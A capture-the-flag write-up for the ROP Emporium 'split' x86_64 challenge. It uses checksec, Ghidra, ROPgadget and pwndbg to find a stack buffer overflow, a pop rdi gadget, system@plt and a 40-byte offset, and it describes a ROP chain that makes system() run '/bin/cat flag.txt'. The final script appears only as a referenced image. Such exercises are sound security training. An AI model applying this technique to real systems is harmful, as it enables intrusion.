## Information
First, let's see the basic information about this binary and security list using `file` and `pwn checksec`.
```
└─$ file split
split: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=98755e64e1d0c1bff48fccae1dca9ee9e3c609e2, not stripped
                                                                                                                             
└─$ pwn checksec split
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```
## Exploit
When running the program we got this promt and the program wait for the input.
```
└─$ ./split
split by ROP Emporium
x86_64

Contriving a reason to ask user for data...
> 
```
Reverse the binary using `ghidra`
- `main` function. This function call pwnme

![main function](./images/main.png)

- `pwnme` function. This function has local buffer `local_28[32]` but the program read input to this buffer by 0x60(96) bytes which can cause buffer overflow. The binary has `No canary found` so we don't need to leak canary.

![pwnme function](./images/pwnme.png)

- `usefulFunction` function. This function is another one that can be found on the left panel in Symbol tree under Function. It called `system("/bin/ls")`.

![usefulFunction](./images/usefulFunction.png)

Our goal is to print the flag to the terminal but we don't have something like `cat flag.txt`. We already know that the program exist system("/bin/ls") so in the binary there will be `system@plt` for us to call with any argument.

There is challenge instruction that stated about string "/bin/cat flag.txt" exist in binary so I use `string` and got this.
```
└─$ strings split
[]A\A]A^A_
split by ROP Emporium
x86_64
Exiting
Contriving a reason to ask user for data...
Thank you!
/bin/ls
;*3$"
**/bin/cat flag.txt**
```
But we need the address where that string was store. The most likely place this string should exist is under `.data` because this segment store the static string.

![target string](./images/cat_flag.png)

The exploit idea is to make `system()` take a `"/bin/cat flag.txt"` as its argument so the gadget for our ROP chain is `pop rdi; ret` which can be found using `ROPgadget`.
```
└─$ ROPgadget --binary ./split | grep "pop rdi"
0x00000000004007c3 : pop rdi ; ret

└─$ ROPgadget --binary ./split | grep "ret"
0x000000000040053e : ret
```
Finding `system@plt` using `gdb` or we can use a convenient function from pwntools like `elf.symbol['system']
```
pwndbg> plt
Section .plt 0x400540 - 0x4005b0:
0x400550: puts@plt
0x400560: system@plt
0x400570: printf@plt
0x400580: memset@plt
0x400590: read@plt
0x4005a0: setvbuf@plt
```
To find how many bytes to reach `saved rip`, we used `gdb` again.
```
pwndbg> cyclic 96
aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaa
pwndbg> r

split by ROP Emporium
x86_64

Contriving a reason to ask user for data...
> aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaa
Thank you!

 RSP  0x7fffffffda08 ◂— 0x6161616161616166 ('faaaaaaa')

pwndbg> cyclic -l faaaaaaa
Finding cyclic pattern of 8 bytes: b'faaaaaaa' (hex: 0x6661616161616161)
Found at offset 40
```
From this point, we already got all of stuff we need for ROP chain
- `system@plt` is at 0x400560.
- `/bin/cat flag.txt` is at 0x601060.
- `pop rdi; ret` is at 0x4007c3.
- `ret' is at 0x40053e for stack alignment in 0x86_64.
- `40 bytes` need to reach `save rip`.
Note: All of this address was fixed because of `No PIE`

Let's construct the exploit script and run it. After payload was injected, the stack looks like this.

![stack](./images/stack_split_64.jpg)

Here is the result.

![pwn](./images/result.png)
